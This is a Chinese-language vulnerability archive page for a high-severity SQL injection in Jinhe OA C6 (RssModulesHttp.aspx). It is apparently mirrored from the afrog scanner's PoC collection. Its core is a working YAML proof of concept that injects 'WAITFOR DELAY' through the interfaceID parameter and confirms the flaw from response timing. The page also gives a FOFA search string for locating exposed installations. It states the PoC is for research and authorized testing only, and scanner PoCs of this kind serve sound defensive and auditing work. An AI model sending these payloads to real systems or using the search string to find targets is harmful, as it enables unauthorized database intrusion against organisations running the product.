---
title: 'jinher-c6-rssmoduleshttp-sqli: 金和OA RssModulesHttp.aspx接口SQL注入'
cve: ''
severity: 高危
type: ''
vendor: 金和
product: 金和OA
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-c6-rssmoduleshttp-sqli.yaml
biupoc_url: https://poc.biu.life/ti/HY8Cy9JgwBaZ9BBn6D4r1AykmAf8Tp5SgCIaiwrDdzeBu0PWpghtEMdi3KRorpv6QTlU1ymMWUbq_iCeWNozX48ssLrQO1_exjZ6TYPMU7AuYuxK4ji3x5C5hZbrhA
references:
- https://www.cnblogs.com/Rainy-Day/p/18217893
- https://cn-sec.com/archives/2509450.html
- https://cn-sec.com/archives/2508245.html
- https://www.ddpoc.com/DVB-2024-6126.html
- https://blog.csdn.net/qq_33608000/article/details/136715288
---

# jinher-c6-rssmoduleshttp-sqli: 金和OA RssModulesHttp.aspx接口SQL注入

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HY8Cy9JgwBaZ9BBn6D4r1AykmAf8Tp5SgCIaiwrDdzeBu0PWpghtEMdi3KRorpv6QTlU1ymMWUbq_iCeWNozX48ssLrQO1_exjZ6TYPMU7AuYuxK4ji3x5C5hZbrhA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：金和OA
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="金和网络-金和OA" && body="/c6/"

## PoC

```yaml
id: jinher-c6-rssmoduleshttp-sqli

info:
  name: 金和OA RssModulesHttp.aspx接口SQL注入
  author: zan8in
  severity: high
  verified: true
  description: |-
    fofa: app="金和网络-金和OA" && body="/c6/"
  reference:
    - https://mp.weixin.qq.com/s/RM0gZfnSs4hsGa6MerqDog
  tags: jinher,sqli
  created: 2024/02/21

rules:
  r0:
    request:
      method: GET
      path: /C6/JHSoft.Web.WorkFlat/RssModulesHttp.aspx/?interfaceID=-1;WAITFOR+DELAY+%270:0:10%27--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r1:
    request:
      method: GET
      path: /C6/JHSoft.Web.WorkFlat/RssModulesHttp.aspx/?interfaceID=-1;WAITFOR+DELAY+%270:0:6%27--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
  r2:
    request:
      method: GET
      path: /C6/JHSoft.Web.WorkFlat/RssModulesHttp.aspx/?interfaceID=-1;WAITFOR+DELAY+%270:0:10%27--
    expression: response.status == 200 && response.latency <= 12000 &&  response.latency >= 10000
  r3:
    request:
      method: GET
      path: /C6/JHSoft.Web.WorkFlat/RssModulesHttp.aspx/?interfaceID=-1;WAITFOR+DELAY+%270:0:6%27--
    expression: response.status == 200 && response.latency <= 8000 &&  response.latency >= 6000
extractors:
  - type: word
    extractor:
      latency1: "6s"
      latency2: "10s"
expression: r0() && r1() && r2() && r3()
```

独立文件：[`pocs/2025/2025_jinher-c6-rssmoduleshttp-sqli-金和oa-rssmoduleshttp-aspx接口sql注入.yaml`](../../pocs/2025/2025_jinher-c6-rssmoduleshttp-sqli-金和oa-rssmoduleshttp-aspx接口sql注入.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/jinher-c6-rssmoduleshttp-sqli.yaml
- https://www.cnblogs.com/Rainy-Day/p/18217893
- https://cn-sec.com/archives/2509450.html
- https://cn-sec.com/archives/2508245.html
- https://www.ddpoc.com/DVB-2024-6126.html
- https://blog.csdn.net/qq_33608000/article/details/136715288
